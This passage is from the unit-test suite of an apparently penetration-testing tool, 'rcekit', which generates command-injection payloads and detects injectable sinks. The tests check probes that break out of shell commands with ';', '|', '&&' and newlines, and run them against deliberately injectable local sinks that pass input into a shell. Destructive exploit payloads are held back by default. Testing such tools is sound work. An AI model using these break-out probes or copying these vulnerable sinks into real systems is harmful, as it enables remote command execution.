        # The run errored, so the counts line carries a painted `error=1`.
        self.assertIn(rcekit.TIER_SGR["error"] + "error=1" + rcekit.SGR_RESET,
                      result.stdout)
        # The configuration echo is not a verdict and stays plain.
        for line in result.stdout.splitlines():
            if line.startswith("[config] sink shell:"):
                self.assertNotIn("\x1b", line)

    def test_no_escape_sequence_reaches_detect_json(self):
        """`--detect-json` is a published schema and a file. Colour is a
        terminal concern and must not be able to reach it, even forced."""
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "findings.json"
            result = subprocess.run(
                [sys.executable, str(SCRIPT), "--color", "always",
                 "--progress", "plain", "--acknowledge-consent",
                 "--verify-url", "http://127.0.0.1:1/x?cmd=FUZZ",
                 "--methods", "reflected", "--max-payloads", "1",
                 "--environments", "unix", "--contexts", "raw",
                 "--detect-json", str(path)],
                cwd=tmp, capture_output=True, text=True, timeout=180)
            self.assertEqual(result.returncode, 0, result.stderr[-400:])
            raw = path.read_bytes()
        self.assertNotIn(b"\x1b", raw)
        self.assertNotIn(b"[0m", raw)
        json.loads(raw.decode("utf-8"))


class ProgressTestCase(unittest.TestCase):
    """The minutes between the plan and the report, which were silent.

    Everything here is about where the line may and may not appear. It is
    stderr-only and terminal-only by default, because a carriage return in a
    captured log is not progress -- it is damage to a file somebody is going to
    read later."""

    class _TTY(io.StringIO):
        def isatty(self):
            return True

    def tearDown(self):
        rcekit.start_progress("none")

    def test_auto_draws_on_a_terminal(self):
        stream = self._TTY()
        progress = rcekit.start_progress("auto", total=100, stream=stream)
        self.assertIsNotNone(progress)
        progress.tick("reflected", "unix/raw", 7)
        written = stream.getvalue()
        self.assertTrue(written.startswith("\r"))
        self.assertIn("reflected", written)
        self.assertIn("unix/raw", written)
        self.assertIn("7/~100 probes", written)

    def test_auto_is_silent_when_stderr_is_not_a_terminal(self):
        self.assertIsNone(rcekit.start_progress("auto", stream=io.StringIO()))

    def test_none_is_silent_even_on_a_terminal(self):
        self.assertIsNone(rcekit.start_progress("none", stream=self._TTY()))

    def test_plain_writes_whole_lines_and_works_on_a_pipe(self):
        stream = io.StringIO()
        progress = rcekit.start_progress("plain", total=None, stream=stream)
        self.assertIsNotNone(progress)
        for sent in range(1, rcekit.Progress.PLAIN_EVERY + 1):
            progress.tick("eval", "php/raw", sent)
        written = stream.getvalue()
        self.assertNotIn("\r", written)
        self.assertTrue(written.endswith("\n"))
        self.assertEqual(len(written.strip().splitlines()), 1,
                         "one line per PLAIN_EVERY probes, not one per probe")

    def test_redraws_are_rate_limited(self):
        stream = self._TTY()
        progress = rcekit.start_progress("auto", stream=stream)
        progress.tick("reflected", "unix/raw", 1)
        after_first = len(stream.getvalue())
        progress.tick("reflected", "unix/raw", 2)
        self.assertEqual(len(stream.getvalue()), after_first,
                         "a second draw inside the window should be dropped")
        time.sleep(rcekit.Progress.MIN_REDRAW_S + 0.05)
        progress.tick("reflected", "unix/raw", 3)
        self.assertGreater(len(stream.getvalue()), after_first)

    def test_clear_blanks_the_line_and_returns_to_column_zero(self):
        stream = self._TTY()
        progress = rcekit.start_progress("auto", stream=stream)
        progress.tick("reflected", "unix/raw", 1)
        progress.clear()
        written = stream.getvalue()
        self.assertTrue(written.endswith("\r"))
        self.assertIn("    ", written, "the line is blanked, not just rewound")

    def test_clear_progress_is_safe_with_no_run_in_flight(self):
        """The OOB listener calls it from its own thread and has no way to
        know whether a progress line exists."""
        rcekit.start_progress("none")
        rcekit.clear_progress()

    def test_a_hit_line_clears_the_progress_line_first(self):
        """`[HIT]` is evidence. It must not be printed into the middle of a
        line the main thread was drawing."""
        import contextlib

        stream = self._TTY()
        progress = rcekit.start_progress("auto", stream=stream)
        progress.tick("oob", "unix/raw", 4)
        self.assertTrue(stream.getvalue())
        listener = rcekit.OOBListener()
        buffer = io.StringIO()
        with contextlib.redirect_stdout(buffer):
            listener.record("http", "10.0.0.5", "host.oob.test", "/cb")
        self.assertIn("[HIT]", buffer.getvalue())
        self.assertTrue(stream.getvalue().endswith("\r"),
                        "the progress line should have been erased")

    def test_the_line_is_clamped_so_it_can_be_erased(self):
        """A line that wraps cannot be erased by one carriage return."""
        stream = self._TTY()
        progress = rcekit.start_progress("auto", total=10 ** 9, stream=stream)
        progress.tick("a-very-long-method-name" * 8, "env/context" * 8, 1)
        drawn = stream.getvalue().lstrip("\r").rstrip()
        self.assertLessEqual(len(drawn), max(20, shutil.get_terminal_size().columns))


class ProgressDenominatorTestCase(unittest.TestCase):
    """The number the operator watches has to be the number the pre-flight
    promised.

    `--max-payloads` means two things, and this is where the difference bites:
    on a single point it is one allowance shared by every method, and under
    enumeration it is granted per point *per question*. The cost line learned
    that the hard way -- its comment records advertising 44 requests for a run
    that sent 80 -- and the progress denominator then made the identical
    mistake, estimating the cap once and watching 24 probes climb past a
    denominator of 12.

    So the rule is not "estimate it correctly twice", it is "read the figure
    the cost line already computed". Both tests below exist to keep a third
    estimate from appearing."""

    def _records(self):
        gen = RCEKit()
        records = list(gen.generate_payload_records(
            mode="detection", selected_environments=["unix"],
            selected_contexts=["raw"], selected_encodings=["none"]))
        self.assertTrue(records, "no unix/raw records to estimate from")
        return gen, records

    def test_counting_the_cap_once_understates_a_multi_question_run(self):
        """The trap itself, so the guard below is not protecting nothing.

        If these two figures were ever equal, the structural test would pass on
        a codebase where the bug had been reintroduced."""
        gen, records = self._records()
        methods = ["reflected", "deser"]
        questions = {}
        for name in methods:
            questions.setdefault(rcekit.detection_question(name), []).append(name)
        self.assertGreater(len(questions), 1, "these methods ask one question")

        counted_once = gen.estimate_detection_probes(
            records, methods, {}, max_payloads=6)
        per_question = sum(
            gen.estimate_detection_probes(records, group, {}, max_payloads=6)
            for group in questions.values())
        self.assertLess(
            counted_once, per_question,
            "counting --max-payloads once should understate a run that is "
            "granted it per question; if these are equal this whole test case "
            "has stopped describing the engine")

    def test_the_progress_total_is_read_from_the_cost_line_figure(self):
        """Structural, because the arithmetic is right by construction once
        both lines read one variable -- and wrong again the moment somebody
        adds a second estimate beside it.

        `per_point` is the enumeration figure, estimated per question and
        summed; `per_run` is the single-point and chain figure. A `total=`
        built from anything else is the bug coming back."""
        tree = ast.parse(SCRIPT.read_text(encoding="utf-8"))
        main = next((node for node in ast.walk(tree)
                     if isinstance(node, ast.FunctionDef) and node.name == "main"),
                    None)
        self.assertIsNotNone(main, "rcekit.py has no main() to read")

        checked = 0
        for node in ast.walk(main):
            if not (isinstance(node, ast.Call)
                    and isinstance(node.func, ast.Name)
                    and node.func.id == "start_progress"):
                continue
            total = next((kw.value for kw in node.keywords if kw.arg == "total"),
                         None)
            self.assertIsNotNone(
                total, f"start_progress at line {node.lineno} passes no total; "
                       "a progress line with no denominator tells the operator "
                       "nothing about how much is left")
            names = {inner.id for inner in ast.walk(total)
                     if isinstance(inner, ast.Name)}
            self.assertTrue(
                names & {"per_point", "per_run"},
                f"start_progress at line {node.lineno} builds its total from "
                f"{sorted(names)} rather than from the cost line's own "
                "per_point/per_run; a second estimate is how the denominator "
                "came to disagree with the pre-flight")
            calls = {inner.func.id for inner in ast.walk(total)
                     if isinstance(inner, ast.Call)
                     and isinstance(inner.func, ast.Name)}
            self.assertNotIn(
                "estimate_detection_probes", calls,
                f"start_progress at line {node.lineno} estimates the total "
                "again instead of reusing the figure already printed")
            checked += 1

        self.assertGreaterEqual(
            checked, 2,
            "expected a start_progress call on the enumeration path and one on "
            "the single-point/chain path; this check is no longer reading main")


class DestructiveHoldBackTestCase(unittest.TestCase):
    """A payload that installs a backdoor or destroys data must be held back by
    default on EVERY live path. The single-request verifier did this and the
    multi-step chain did not, so the blast radius of a run depended on which
    delivery path it took."""

    def setUp(self):
        self.gen = RCEKit()

    def _records(self, max_safety):
        return list(self.gen.generate_payload_records(
            mode="exploit", max_safety=max_safety, include_blocking=False))

    def test_destructive_payloads_are_held_back_by_default(self):
        records = self._records("stateful")
        destructive = [r for r in records if r.destructive]
        self.assertTrue(destructive, "corpus should contain destructive payloads to exercise this")
        to_send, held = partition_destructive(records, allow_destructive=False)
        self.assertEqual(held, len(destructive))
        self.assertFalse([r for r in to_send if r.destructive])

    def test_opt_in_lets_them_through(self):
        records = self._records("stateful")
        to_send, held = partition_destructive(records, allow_destructive=True)
        self.assertEqual(held, 0)
        self.assertEqual(len(to_send), len(records))

    def test_chain_run_holds_back_destructive_payloads(self):
        # End-to-end through the CLI: the chain path must print the same
        # pre-flight plan and hold-back notice as --verify-url. Raising the risk
        # tier is what surfaces destructive payloads at all.
        with local_target(lambda *a: (200, "ok")) as base, tempfile.TemporaryDirectory() as tmp:
            chain = Path(tmp) / "chain.json"
            chain.write_text(json.dumps({
                "base": base,
                "steps": [{"name": "deliver", "method": "POST", "path": "/run",
                           "form": {"cmd": "FUZZ"}}],
            }))
            result = subprocess.run(
                [sys.executable, str(SCRIPT), "--acknowledge-consent",
                 "--categories", "file_operations", "--environments", "unix",
                 "--verify-active-risk", "stateful", "--max-payloads", "3",
                 "--verify-chain", str(chain)],
                cwd=tmp, capture_output=True, text=True, timeout=120)
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertIn("[plan]", result.stdout)
        self.assertIn("holding back", result.stdout)
        self.assertIn("--verify-allow-destructive", result.stdout)


class CleartextCaptureWarningTestCase(unittest.TestCase):
    """A portless capture stays http so lab and internal targets keep working,
    so the cleartext risk is surfaced instead of defaulted away: the inferred
    scheme is always reported, and a captured session about to go out in the
    clear is named."""

    def _run_with_request(self, raw, *extra):
        with tempfile.TemporaryDirectory() as tmp:
            req = Path(tmp) / "req.txt"
            # Bytes, not text. A capture is what came off the wire, and `raw`
            # already spells its own CRLF line endings -- writing it in text mode
            # translates the `\n` of each `\r\n` again, so the file on disk holds
            # `\r\r\n` and the parser finds no headers at all. The fixture then
            # tested the "could not build a request" path while claiming to test
            # the scheme notice.
            #
            # `write_text(..., newline="")` would say the same thing, but it
            # arrived in Python 3.10 and this project supports 3.8.
            req.write_bytes(raw.encode())
            return subprocess.run(
                [sys.executable, str(SCRIPT), "--acknowledge-consent",
                 "--categories", "basic_enum", "--environments", "unix",
                 "--max-payloads", "1", "-r", str(req), *extra],
                cwd=tmp, capture_output=True, text=True, timeout=120)

    def test_credential_header_over_plain_http_is_flagged(self):
        result = self._run_with_request(
            "GET /q?a=FUZZ HTTP/1.1\r\nHost: 127.0.0.1:1\r\n"
            "Authorization: Bearer secret\r\nCookie: session=abc\r\n\r\n")
        self.assertIn("inferred http", result.stdout)
        self.assertIn("replayed over plain HTTP", result.stdout)
        self.assertIn("Authorization", result.stdout)
        self.assertIn("Cookie", result.stdout)
        self.assertIn("--request-scheme", result.stdout)
        self.assertNotIn("secret", result.stdout)  # names the header, never its value

    def test_no_warning_without_credential_headers(self):
        result = self._run_with_request(
            "GET /q?a=FUZZ HTTP/1.1\r\nHost: 127.0.0.1:1\r\nAccept: */*\r\n\r\n")
        self.assertIn("inferred http", result.stdout)
        self.assertNotIn("replayed over plain HTTP", result.stdout)

    def test_no_warning_when_the_scheme_was_given_explicitly(self):
        result = self._run_with_request(
            "GET /q?a=FUZZ HTTP/1.1\r\nHost: 127.0.0.1:1\r\n"
            "Authorization: Bearer secret\r\n\r\n",
            "--request-scheme", "http")
        self.assertNotIn("inferred http", result.stdout)
        self.assertNotIn("replayed over plain HTTP", result.stdout)

    def test_the_capture_reaches_disk_byte_for_byte(self):
        """The fixture is the thing under test here, and it was broken.

        Two of the three tests above assert that something *is* printed, so they
        failed when the capture stopped parsing. The third asserts that nothing
        is printed — and passed throughout, for the wrong reason: a request that
        cannot be built prints no scheme notice either. A control that stays
        green while the fixture rots is exactly what this project refuses to
        accept from a benchmark case, so the fixture gets its own guard."""
        raw = "GET /q?a=FUZZ HTTP/1.1\r\nHost: 127.0.0.1:1\r\n\r\n"
        with tempfile.TemporaryDirectory() as tmp:
            req = Path(tmp) / "req.txt"
            req.write_bytes(raw.encode())
            on_disk = req.read_bytes()
        self.assertEqual(on_disk, raw.encode())
        self.assertNotIn(b"\r\r\n", on_disk)


class OutputFailureTestCase(unittest.TestCase):
    """The generated file IS the deliverable, so a write that failed must not be
    reported as a successful run."""

    def test_unwritable_output_path_exits_non_zero(self):
        result = subprocess.run(
            [sys.executable, str(SCRIPT), "--detection-only", "--environments", "unix",
             "-o", "/no/such/directory/out.txt"],
            cwd=str(REPO_ROOT), capture_output=True, text=True, timeout=120)
        self.assertEqual(result.returncode, 1)
        self.assertIn("Unable to write output", result.stdout)
        self.assertNotIn("Generated", result.stdout)

    def test_write_failure_propagates_to_the_caller(self):
        gen = RCEKit()
        with self.assertRaises(OSError):
            gen.save_payloads_to_file(
                file_path="/no/such/directory/out.txt", mode="detection",
                selected_environments=["unix"])


class AuditRedactionTestCase(unittest.TestCase):
    """The audit trail records what was fired and by whom. Verification headers
    routinely carry the session that makes the target reachable at all, and a
    credential must not be persisted to disk just to record that a header was
    sent."""

    def test_sensitive_header_values_are_masked(self):
        masked = RCEKit.redact_headers([
            "Authorization: Bearer SUPERSECRET",
            "Cookie: session=SUPERSECRET",
            "X-Api-Key: SUPERSECRET",
            "Content-Type: application/json",
        ])
        self.assertEqual(masked[:3], ["Authorization: <redacted>",
                                      "Cookie: <redacted>",
                                      "X-Api-Key: <redacted>"])
        self.assertEqual(masked[3], "Content-Type: application/json")

    def test_header_names_survive_so_the_trail_stays_useful(self):
        masked = RCEKit.redact_headers(["Authorization: Bearer x"])
        self.assertIn("Authorization", masked[0])

    def test_no_headers_is_passed_through(self):
        self.assertIsNone(RCEKit.redact_headers(None))
        self.assertEqual(RCEKit.redact_headers([]), [])

    def test_credentials_never_reach_the_audit_log_on_disk(self):
        with tempfile.TemporaryDirectory() as tmp:
            out = Path(tmp) / "p.txt"
            result = subprocess.run(
                [sys.executable, str(SCRIPT), "--acknowledge-consent",
                 "--categories", "basic_enum", "--environments", "unix",
                 "--max-payloads", "1", "-o", str(out),
                 "--verify-header", "Authorization: Bearer SUPERSECRET"],
                cwd=tmp, capture_output=True, text=True, timeout=120)
            self.assertEqual(result.returncode, 0, result.stderr)
            audit = (Path(tmp) / "exploit_audit.log").read_text(encoding="utf-8")
        self.assertNotIn("SUPERSECRET", audit)
        self.assertIn("Authorization", audit)
        self.assertIn("redacted", audit)


class SeparatorSweepTestCase(unittest.TestCase):
    """Shell probes sweep several command separators. A sink that filters ';' —
    the most common partial mitigation there is — stays exploitable through a
    pipe, a chain operator or a newline, so a probe that only ever tried ';'
    reported a genuinely vulnerable target as negative."""

    def setUp(self):
        self.gen = RCEKit()
        self.rec = make_record(environment="unix", context="raw")

    def _payloads(self, config=None, record=None):
        import random as _random
        method = ReflectedMath(self.gen, config or {})
        return [p.payload for p in method.build_probes(record or self.rec, _random.Random(1))]

    def test_probes_cover_every_default_separator(self):
        payloads = self._payloads()
        for separator in ("; ", "| ", "|| ", "&& ", "\n"):
            with self.subTest(separator=separator):
                self.assertTrue(any(p.startswith(separator) for p in payloads),
                                f"no probe breaks out with {separator!r}")

    def test_newline_separator_is_a_real_newline_not_percent_0a(self):
        # The delivery layer percent-encodes each probe for its injection point,
        # so a literal "%0a" would reach the sink as the text %250a. Only a real
        # newline survives that round trip.
        payloads = self._payloads()
        self.assertTrue(any(p.startswith("\n") for p in payloads))
        self.assertFalse(any(p.startswith("%0a") for p in payloads))
        newline_probe = next(p for p in payloads if p.startswith("\n"))
        self.assertEqual(self.gen._encode_for_location(newline_probe, "query_value")[:3], "%0A")

    def test_separators_are_configurable(self):
        # The space-free shape trims the separator's trailing space on purpose,
        # so match the separator itself rather than the spelling.
        payloads = self._payloads({"separators": ["| "]})
        self.assertTrue(payloads)
        self.assertTrue(all(p.startswith("| ") or p.startswith("|e") for p in payloads),
                        payloads)

    def test_sink_raw_still_sends_bare_commands(self):
        # With --sink-raw the input IS the whole command, so no probe may carry
        # a leading separator -- whichever command shape it uses.
        payloads = self._payloads({"sink_raw": True})
        self.assertTrue(payloads)
        for payload in payloads:
            with self.subTest(payload=payload):
                self.assertRegex(payload, r"^(echo|awk|expr)(\s|\$\{IFS\})")

    def test_file_probes_get_a_distinct_target_file_per_separator(self):
        # Sharing one filename would make every probe's followup succeed as soon
        # as any separator wrote it, so a confirmation could not say which
        # break-out worked and its cleanup would name another probe's file.
        import random as _random
        probes = FileBased(self.gen, {"webroot": "/var/www/html",
                                      "web_base_url": "http://t"}).build_probes(
            self.rec, _random.Random(1))
        # Five separators plus the `raw` rung's separator-free probe.
        self.assertEqual(len(probes), 6)
        urls = {p.followup["url"] for p in probes}
        tokens = {p.expected for p in probes}
        self.assertEqual(len(urls), len(probes))
        self.assertEqual(len(tokens), len(probes))
        for probe in probes:
            self.assertIn(probe.followup["path"].rsplit("/", 1)[-1], probe.followup["cleanup"])

    def test_aggregate_timing_screens_every_separator_then_commits_to_one(self):
        # ParametricTime reads a probe series as one measurement, so it cannot
        # mix separators through the regression. It screens them instead: one
        # cheap probe each, then the full regression through whichever one
        # actually delayed. Locking it to ';' alone reported a blind sink that
        # merely filters ';' as negative, while '| sleep 3' delayed on it.
        import random as _random
        method = ParametricTime(self.gen, {"time_base": 1.0})
        # Only the pipe breaks out on this imaginary sink. Drive the screen to
        # exhaustion: it runs in waves, so a separator missing from the first
        # batch is held back, not dropped.
        series, batch, regression = [], method.build_probes(self.rec, _random.Random(1)), []
        while batch:
            if all(p.phase == "regress" for p in batch):
                regression = batch
                break
            series += [(p, Observation(status=200, body="",
                                       elapsed=(p.delay_s or 0.0) + 0.05 if p.separator == "| "
                                       else 0.05)) for p in batch]
            batch = method.next_probes(series)
        screened = {p.payload[:2] for p, _ in series}
        for separator in ("; ", "| "):
            with self.subTest(separator=separator):
                self.assertIn(separator, screened)
        self.assertTrue(regression)
        self.assertEqual({p.separator for p in regression}, {"| "})

    def test_a_pipe_only_sink_is_now_confirmed(self):
        # End-to-end against a real sink that strips ';' and '&': exploitable
        # through a pipe, and previously reported negative.
        import os

        def route(method, path, params, headers, body):
            query = params.get("q", "").replace(";", "").replace("&", "")
            pipe = sh_popen("echo probing " + query + " 2>&1")
            out = pipe.read()
            pipe.close()
            return 200, out

        with local_target(route) as base:
            results = self.gen.run_detection(
                [self.rec], url=f"{base}/x?q=FUZZ", methods=["reflected"])
        self.assertTrue([r for r in results if r["verdict"] == "executed"],
                        "a ';'-filtering sink must still be confirmed via another separator")

    def test_a_non_vulnerable_sink_stays_negative_under_the_sweep(self):
        # The sweep multiplies probes, so re-prove the precision it could erode.
        def route(method, path, params, headers, body):
            return 200, "you searched for: " + params.get("q", "")

        with local_target(route) as base:
            results = self.gen.run_detection(
                [self.rec], url=f"{base}/x?q=FUZZ", methods=["reflected"])
        self.assertTrue(results)
        self.assertFalse([r for r in results if r["verdict"] == "executed"])


class SelfSeparatingContextTestCase(unittest.TestCase):
    """A shell-quoted context's prefix already ends in a separator, so a probe
    must not add another. The generator has guarded this since it was found
    there; the detection engine had not, which made ``shell_single_quoted`` —
    the one context that actually fits a quoted sink — emit ``'; ; cmd`` and
    fail on exactly the sink it was for."""

    def setUp(self):
        self.gen = RCEKit()

    def _probe(self, context):
        import random as _random
        return ReflectedMath(self.gen).build_probes(
            make_record(environment="unix", context=context), _random.Random(1))[0].payload

    def test_quoted_contexts_do_not_double_the_separator(self):
        for context, prefix in (("shell_single_quoted", "'; "), ("shell_double_quoted", '"; ')):
            with self.subTest(context=context):
                payload = self._probe(context)
                self.assertTrue(payload.startswith(prefix), payload)
                self.assertNotIn("; ; ", payload)

    def test_unquoted_context_still_supplies_its_own_separator(self):
        self.assertTrue(self._probe("raw").startswith("; "))

    def test_generator_and_detection_share_one_definition(self):
        # The duplication is what let the two drift apart in the first place.
        self.assertEqual(rcekit.SELF_SEPARATING_CONTEXTS,
                         {"shell_single_quoted", "shell_double_quoted"})

    def test_a_single_quoted_sink_is_confirmed_with_its_own_context(self):
        import os

        def route(method, path, params, headers, body):
            pipe = sh_popen("sh -c \"echo probing '" + params.get("q", "") + "'\" 2>&1")
            out = pipe.read()
            pipe.close()
            return 200, out

        with local_target(route) as base:
            results = self.gen.run_detection(
                [make_record(environment="unix", context="shell_single_quoted")],
                url=f"{base}/x?q=FUZZ", methods=["reflected"])
        self.assertTrue([r for r in results if r["verdict"] == "executed"],
                        "shell_single_quoted must confirm on a single-quoted sink")


class ShellCapableEnvironmentTestCase(unittest.TestCase):
    """An ``environment`` names what runs the application, not what executes the
    injected command. PHP's system(), Python's os.system() and Node's
    child_process.exec() all hand the string to /bin/sh, and the corpus has
    always shipped those sinks — but the shell methods gated on the shell
    environments alone, so scoping a run to the language the application is
    written in sent no shell probes and reported a clean negative."""

    def setUp(self):
        self.gen = RCEKit()
        self.config = {"webroot": "/var/www/html", "web_base_url": "http://t"}

    def _rec(self, env):
        return make_record(environment=env, context="raw")

    def test_language_runtimes_get_shell_probes(self):
        for env in ("php", "python", "nodejs", "java", "dotnet", "ruby", "perl", "go"):
            for cls in (ReflectedMath, FileBased, ParametricTime):
                with self.subTest(environment=env, method=cls.name):
                    self.assertTrue(cls(self.gen, self.config).applicable(self._rec(env)))

    def test_shell_environments_still_apply(self):
        for env in ("unix", "docker", "kubernetes", "windows"):
            with self.subTest(environment=env):
                self.assertTrue(ReflectedMath(self.gen).applicable(self._rec(env)))

    def test_data_layer_environments_stay_out(self):
        # Reaching a shell from these needs a distinct escalation (xp_cmdshell,
        # COPY FROM PROGRAM, a resolver into a command sink) and so a distinct
        # probe; claiming applicability would only send probes that cannot fire.
        for env in ("sql", "graphql", "mongodb"):
            with self.subTest(environment=env):
                self.assertFalse(ReflectedMath(self.gen).applicable(self._rec(env)))

    def test_language_runtime_probes_take_the_unix_shape(self):
        # A language runtime does not say which OS it runs on; --environments
        # windows stays the way to get cmd.exe probes.
        import random as _random
        probe = ReflectedMath(self.gen).build_probes(self._rec("php"), _random.Random(1))[0]
        self.assertIn("$((", probe.payload)
        self.assertNotIn("set /a", probe.payload)

    def test_php_system_sink_is_confirmed_under_its_own_environment(self):
        import os

        def route(method, path, params, headers, body):
            pipe = sh_popen("echo pinging " + params.get("q", "") + " 2>&1")
            out = pipe.read()
            pipe.close()
            return 200, out

        with local_target(route) as base:
            results = self.gen.run_detection(
                [self._rec("php")], url=f"{base}/x?q=FUZZ", methods=["reflected"])
        self.assertTrue([r for r in results if r["verdict"] == "executed"],
                        "a system() sink must confirm under --environments php")


class NoProbesBuiltTestCase(unittest.TestCase):
    """A run that built no probes tested nothing, and used to end in silence and
    exit 0 — indistinguishable from a target that came back clean."""

    def _run(self, *args, cwd=None):
        return subprocess.run(
            [sys.executable, str(SCRIPT), *args],
            cwd=str(cwd or REPO_ROOT), capture_output=True, text=True, timeout=120)

    def _detect(self, *extra):
        return self._run("--acknowledge-consent", "--contexts", "raw", "--max-payloads", "3",
                         "--verify-url", "http://127.0.0.1:9/?q=FUZZ", *extra)

    def test_zero_probes_is_reported_and_exits_non_zero(self):
        result = self._detect("--environments", "mongodb", "--categories", "nosql_injection",
                              "--methods", "reflected")
        self.assertEqual(result.returncode, 1, result.stdout)
        self.assertIn("NOTHING WAS TESTED", result.stdout)
        self.assertIn("not a negative result", result.stdout)

    def test_the_message_names_the_environment_and_the_way_out(self):
        result = self._detect("--environments", "mongodb", "--categories", "nosql_injection",
                              "--methods", "reflected")
        self.assertIn("mongodb", result.stdout)
        self.assertIn("--environments unix", result.stdout)
        self.assertIn("--methods eval", result.stdout)

    def test_a_run_that_did_send_probes_is_unaffected(self):
        # Nothing listens on port 9, so every probe errors — but probes were
        # built, so this stays the ordinary reporting path.
        result = self._detect("--environments", "unix", "--categories", "basic_enum",
                              "--methods", "reflected")
        self.assertEqual(result.returncode, 0, result.stdout)
        self.assertNotIn("NOTHING WAS TESTED", result.stdout)
        self.assertIn("NEVER REACHED THE TARGET", result.stdout)


class FilteredWaveTestCase(unittest.TestCase):
    """An adaptive method holds separators back in waves. When the declared
    profile empties the *first* wave, that is not the method running out of
    ideas — a sink that strips `;` and `|` still takes `&&`, a newline, or the
    bare command, and those live in the waves that follow.

    Treating an emptied wave as the end skipped every one of them, and the
    engine then reported `negative` from a series that never left wave one:
    "we reached the target and found nothing", about probes that were never
    sent. That is the exact misreport the tier rules exist to prevent, arriving
    through the filter added to stop wasting probes."""

    def _sink_reachable_only_by(self, token):
        import http.server
        import socketserver
        import threading
        import time as _time
        import urllib.parse as up

        class Handler(http.server.BaseHTTPRequestHandler):
            def log_message(self, *a):
                pass

            def do_GET(self):
                query = up.parse_qs(up.urlparse(self.path).query).get("q", [""])[0]
                # Executes only when broken out of with `token`; a sleep in any
                # other shape is inert text, exactly as a filtered sink behaves.
                if token in query and "sleep" in query:
                    try:
                        _time.sleep(float(query.split("sleep")[1].split()[0]))
                    except (ValueError, IndexError):
                        pass
                self.send_response(200)
                self.end_headers()
                self.wfile.write(b"ok")

        server = socketserver.ThreadingTCPServer(("127.0.0.1", 0), Handler)
        threading.Thread(target=server.serve_forever, daemon=True).start()
        self.addCleanup(server.server_close)
        self.addCleanup(server.shutdown)
        return server.server_address[1]

    def test_a_later_wave_still_runs_when_the_profile_empties_the_first(self):
        port = self._sink_reachable_only_by("&&")
        gen = RCEKit()
        results = gen.run_detection(
            [make_record(environment="unix", context="raw")],
            url=f"http://127.0.0.1:{port}/?q=FUZZ", methods=["time"],
            # Removes every probe of the first screening wave and none of the
            # second's.
            config={"time_base": 1, "deny_chars": ";|"}, timeout=8)
        self.assertTrue([r for r in results if "&&" in (r.get("payload") or "")],
                        "the wave the filter left intact must still be sent")
        self.assertIn("timing-sink", {r["verdict"] for r in results},
                      "the sink is reachable through a surviving separator")

    def test_the_cost_estimate_counts_the_wave_the_run_will_send(self):
        """The preflight line is an audit or it is noise.

        The estimate is documented as a floor, because a wave an adaptive method
        picks *after seeing timings* cannot be predicted from here. A floor of
        zero on a run that fires six requests is not a conservative floor
        though, it is a wrong one -- and that is what this configuration
        produced once the run learned to continue past an emptied wave."""
        import random

        record = make_record(environment="unix", context="raw")
        # One carrier, first wave entirely denied, later separators intact.
        config = {"time_base": 1, "deny_chars": ";|",
                  "sink_shapes": ("sep", "chain", "newline", "raw")}
        method = ParametricTime(RCEKit(), config)
        first = method.build_probes(record, random.Random(0))
        self.assertTrue(first, "precondition: the method offers a first wave")
        self.assertEqual(method.filter_probes(first)[0], [],
                         "precondition: the profile empties that wave")

        estimate = RCEKit().estimate_detection_probes([record], ["time"], config)
        self.assertGreater(estimate, 0,
                           "the floor must cover the wave the run will actually send")

    def test_a_method_with_nothing_left_to_offer_still_stops(self):
        # The other half of the same branch: when the method itself is done, the
        # loop must end rather than spin to the round cap.
        port = self._sink_reachable_only_by("&&")
        gen = RCEKit()
        results = gen.run_detection(
            [make_record(environment="unix", context="raw")],
            url=f"http://127.0.0.1:{port}/?q=FUZZ", methods=["time"],
            config={"time_base": 1}, timeout=8)
        self.assertTrue(results)


class TargetProfileProbeFilterTestCase(unittest.TestCase):
    """`--deny-chars` / `--max-length` describe a filter the tester has already
    measured. They reached the corpus and stopped there, so a run that had been
    told "this target strips quotes" still spent its budget on every
    quote-carrying rung of the probe ladder — requests structurally unable to
    confirm, taken from the points that had not been tested yet.

    The filter only ever *removes* probes, so the one way it could do harm is by
    removing too many and manufacturing a false negative. Hence the two halves
    below: the surviving shapes are pinned, and an emptied ladder must reach
    `nothing-tested`, never `negative`."""

    def setUp(self):
        self.gen = RCEKit()
        self.record = make_record(environment="unix", context="raw")

    def _probes(self, method_cls=ReflectedMath, **config):
        import random
        method = method_cls(self.gen, config)
        built = method.build_probes(self.record, random.Random(7))
        kept, reasons = method.filter_probes(built)
        return built, kept, reasons

    def test_a_denied_separator_leaves_the_others_standing(self):
        # The point of the separator table: a sink that strips ';' is still
        # reachable through a pipe, a chain operator or a newline. Dropping the
        # ';' rung must not drop those with it.
        built, kept, reasons = self._probes(deny_chars=";")
        self.assertTrue(kept, "denying ';' must not empty the ladder")
        self.assertLess(len(kept), len(built))
        self.assertFalse([p for p in kept if ";" in p.payload])
        for survivor in ("| ", "&& ", "\n"):
            self.assertTrue([p for p in kept if p.payload.startswith(survivor)],
                            f"probes led by {survivor!r} must survive a ';' filter")
        self.assertTrue(all("contains" in reason for reason in reasons))

    def test_denied_quotes_drop_the_quote_carrying_shapes_only(self):
        # The awk shape carries single quotes; the $(( )) and ${IFS} shapes do
        # not. A quote filter must cost the first and keep the rest.
        _, kept, _ = self._probes(deny_chars="'\"")
        self.assertTrue(kept)
        self.assertFalse([p for p in kept if "'" in p.payload or '"' in p.payload])
        self.assertTrue([p for p in kept if "$((" in p.payload],
                        "the arithmetic shape carries no quote and must survive")

    def test_max_length_drops_the_long_shapes_and_keeps_the_short_ones(self):
        # The ceiling is read off the shapes that exist rather than written
        # out. It was 40, picked when a bare `expr a + b` was the shortest
        # probe at around 20 characters; retiring that shape in 3.0.1 left the
        # shortest at 41, so the ceiling fell below every probe, the check
        # partitioned nothing, and it failed on an empty `kept` -- a stale
        # constant reporting as a filter bug. Taking the shortest length means
        # the split is real whatever the shape set becomes.
        lengths = sorted(len(p.payload) for p in self._probes()[0])
        self.assertLess(lengths[0], lengths[-1],
                        "a ceiling cannot partition probes that are all one length")
        ceiling = lengths[0]
        built, kept, reasons = self._probes(max_length=ceiling)
        self.assertTrue(kept)
        self.assertLess(len(kept), len(built))
        self.assertTrue(all(len(p.payload) <= ceiling for p in kept))
        self.assertTrue(all("--max-length" in reason for reason in reasons))

    def test_the_literal_form_is_what_is_checked(self):
        # Deliberately stricter than the corpus check, which is applied to the
        # *encoded* payload and so lets a URL-encoded quote through. Transport
        # encoding is undone by the server before the value reaches the sink, so
        # the literal character is what the application's filter will see.
        method = ReflectedMath(self.gen, {"deny_chars": "'"})
